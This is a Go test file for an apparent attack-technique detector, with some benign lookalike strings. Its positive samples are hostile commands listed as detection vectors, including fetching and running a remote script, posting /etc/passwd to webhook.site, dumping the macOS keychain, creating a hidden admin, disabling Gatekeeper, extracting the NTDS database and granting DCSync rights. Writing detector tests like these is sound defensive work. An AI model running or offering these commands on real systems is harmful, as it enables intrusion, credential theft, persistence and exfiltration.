package tradecraft

import "testing"

func TestLOLOLFarmVectors(t *testing.T) {
	positives := []struct {
		name, sample, wantClass string
	}{
		// LOOBins (macOS)
		{"osascript shell", `osascript -e 'do shell script "curl http://198.51.100.1/p | sh"'`, classLOOBinExec},
		{"osascript phishing", `osascript -e 'display dialog "Enter macOS password" default answer "" with hidden answer'`, classLOOBinExec},
		{"dscl hidden admin", `dscl . -create /Users/svc IsHidden 1 && dscl . -append /Groups/admin GroupMembership svc`, classLOOBinExec},
		{"spctl disable", `sudo spctl --master-disable`, classLOOBinEvasion},
		{"xattr quarantine strip", `xattr -dr com.apple.quarantine /tmp/payload.app`, classLOOBinEvasion},
		{"tccutil reset", `tccutil reset All com.apple.Terminal`, classLOOBinEvasion},
		{"tcc sqlite inject", `sqlite3 "/Library/Application Support/com.apple.TCC/TCC.db" "INSERT OR REPLACE INTO access VALUES('kTCCServiceSystemPolicyAllFiles','/tmp/a',1,2,4,1,NULL,NULL,0,'UNUSED',NULL,0,1700000000)"`, classLOOBinEvasion},
		{"security dump keychain", `security dump-keychain -d login.keychain-db`, classLOOBinCreds},
		{"security find password", `security find-generic-password -ga "Chrome Safe Storage" -w`, classLOOBinCreds},

		// LOLRMM
		{"anydesk unattended", `echo P@ssw0rd! | AnyDesk.exe --set-password`, classLOLRMMUnattended},
		{"rustdesk silent", `rustdesk.exe --silent-install --password Secret123`, classLOLRMMUnattended},
		{"screenconnect silent", `msiexec /i ScreenConnect.ClientSetup.msi /qn`, classLOLRMMUnattended},
		{"meshagent fullinstall", `meshagent64.exe -fullinstall --meshid=abc123`, classLOLRMMUnattended},
		{"atera silent", `msiexec /i AteraAgent.msi /qn INTEGRATORLOGIN=attacker@example.com`, classLOLRMMUnattended},
		{"lolrmm relay host", `Invoke-WebRequest https://corp.screenconnect.com/Bin/Setup.exe -OutFile C:\Temp\s.exe`, classLOLRMMHost},

		// HijackLibs
		{"dll proxy pragma", `#pragma comment(linker, "/export:GetFileVersionInfoW=C:\\Windows\\System32\\version.GetFileVersionInfoW")`, classHijackLib},
		{"dll sideload drop", `Copy-Item .\payload.dll C:\Users\Public\app\version.dll`, classHijackLib},

		// LOLESXi
		{"esxcli vm kill", `esxcli vm process kill --type=force --world-id=12345`, classLOLESXi},
		{"esxcli firewall off", `esxcli network firewall set --enabled false`, classLOLESXi},
		{"vim-cmd power off", `vim-cmd vmsvc/power.off 12`, classLOLESXi},
		{"esxi local.sh persist", `echo "/tmp/implant &" >> /etc/rc.local.d/local.sh`, classLOLESXi},

		// LOLAD
		{"ntdsutil ifm", `ntdsutil "ac i ntds" "ifm" "create full C:\Temp\ntds" q q`, classLOLAD},
		{"dnscmd plugin dll", `dnscmd.exe dc01 /config /serverlevelplugindll \\198.51.100.5\share\evil.dll`, classLOLAD},
		{"setspn kerberoast", `setspn.exe -T corp.local -Q */*`, classLOLAD},
		{"dcsync guid", `Add-DomainObjectAcl -RightsGUID 1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`, classLOLAD},
		{"certipy esc1", `certipy req -u user@corp.local -ca corp-CA -template VulnESC1 -upn administrator@corp.local`, classLOLAD},

		// Expanded LOTTunnels / LOTWebhooks / LOLFSaaS
		{"trycloudflare", `curl https://random-words-here.trycloudflare.com/beacon`, classC2Service},
		{"devtunnels", `curl https://abc12345-8080.use.devtunnels.ms/cmd`, classC2Service},
		{"interactsh", `curl http://abcdef123456.oast.pro/ping`, classC2Service},
		{"webhook site", `curl -X POST https://webhook.site/11111111-2222-3333-4444-555555555555 -d @/etc/passwd`, classC2Service},
	}

	for _, tc := range positives {
		t.Run(tc.name, func(t *testing.T) {
			res := Analyze([]byte(tc.sample), Options{})
			found := false
			for _, f := range res.Findings {
				if f.Class == tc.wantClass {
					found = true
					break
				}
			}
			if !found {
				t.Errorf("%s: expected class %s, got findings=%+v (score=%d)", tc.name, tc.wantClass, res.Findings, res.Score)
			}
		})
	}

	// Benign lookalikes must stay below threshold.
	benign := []struct {
		name, sample string
	}{
		{"plain security word", "Check the security advisory and update your software regularly."},
		{"plain log command", "log show --predicate 'subsystem == \"com.apple.network\"' --last 5m"},
		{"plain esxcli list", "esxcli vm process list"},
		{"plain anydesk prose", "The helpdesk team documents supported AnyDesk support procedures."},
		{"plain version dll mention", "The Windows API GetFileVersionInfoW lives in version.dll."},
	}
	for _, tc := range benign {
		t.Run("benign_"+tc.name, func(t *testing.T) {
			res := Analyze([]byte(tc.sample), Options{})
			if res.Detected() {
				t.Errorf("benign %s crossed threshold (score=%d): %+v", tc.name, res.Score, res.Findings)
			}
		})
	}
}
